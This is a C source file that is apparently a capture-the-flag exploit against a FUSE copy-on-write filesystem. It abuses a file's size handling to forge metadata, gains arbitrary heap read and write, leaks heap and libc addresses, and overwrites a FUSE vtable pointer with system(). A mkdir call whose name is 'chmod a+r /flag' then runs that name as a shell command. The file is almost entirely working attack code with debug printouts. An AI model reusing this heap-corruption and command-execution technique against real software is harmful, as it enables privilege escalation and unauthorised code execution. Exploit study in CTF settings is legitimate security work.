#define _GNU_SOURCE
#include<stdio.h>
#include<unistd.h>
#include<fcntl.h>
#include <sys/stat.h>
struct fake_metadata {
    size_t refcnt;
    void* vec_beg;
    void* vec_end;
    void* vec_cap;
};
int fd;

void make_vec(void* start,size_t len){
    int fd_ctl = open("f",O_WRONLY);
    struct fake_metadata data = {.refcnt=1,.vec_beg=start,.vec_end=start+len,.vec_end=start+len};
    pwrite(fd_ctl,&data,32,0);
    close(fd_ctl);
}

typedef unsigned long u64;

struct fake_metadata fm;

void do_leak(){
    int fd_ctl = open("f",O_RDONLY);
    pread(fd_ctl,&fm,32,0);
    close(fd_ctl);
}

int main(){
    chdir("/cow");
    link("not_flag","n1");
    creat("f",0777);
    fd=open("n1",O_RDWR);
    pwrite(fd,"",1,0x10000000000000ull);
    unlink("not_flag");
    make_vec(0,0);

    pwrite(fd,"",1,0);
    do_leak();
    void* heap_base = fm.vec_beg;

    pwrite(fd,"",1,0x410);
    do_leak();
    void* heap_unsort = fm.vec_beg;

    pwrite(fd,"",1,4*4096);

    make_vec(heap_unsort-4096,4096+32);

    struct{
        void* p1,*p2;
    } buf;
    pread(fd,&buf,16,4096);
    // printf("heap_base %p heap_unsort %p leak %p %p\n",heap_base,heap_unsort,buf.p1,buf.p2);
    u64 heap_fuse_vtbl = ((u64)heap_base) - 0x5600be612350ull + 0x5600be612890ull + 0x30 + 0x18;
    printf("heap base %p\n",((u64)heap_base) - 0x5600be612350ull);
    printf("heap fuse vtbl %p\n",heap_fuse_vtbl);
    u64 libc_base = ((u64)buf.p1) - 0x7fbf10e09f10 + 0x7fbf10c00000;
    printf("libc base %p\n",libc_base);
    u64 libc_system = libc_base + 0x53b00;
    printf("fuse vtbl %p system %p\n",heap_fuse_vtbl,libc_system);
    make_vec((void*)(heap_fuse_vtbl),1024);
    pwrite(fd,&libc_system,8,0); // symlink , 48
    close(fd);
    char buffer[100];
    int ret = mkdir("chmod a+r /flag",0); // 实际上，这里直接chmod /flag也可以
    printf("stat ret %d\n",ret);

}